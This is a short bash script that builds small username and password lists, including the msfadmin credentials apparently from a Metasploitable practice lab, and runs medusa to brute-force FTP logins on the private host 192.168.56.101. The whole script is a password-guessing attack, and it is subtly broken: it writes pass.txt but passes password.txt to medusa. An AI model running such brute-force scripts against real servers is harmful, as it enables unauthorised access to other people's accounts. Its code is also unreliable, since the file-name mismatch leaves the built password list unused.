#!/bin/bash

echo -e "user\nmsfadmin\nadmin\nroot" > users.txt

echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt

medusa -h 192.168.56.101 -U users.txt -P password.txt -M ftp -t 6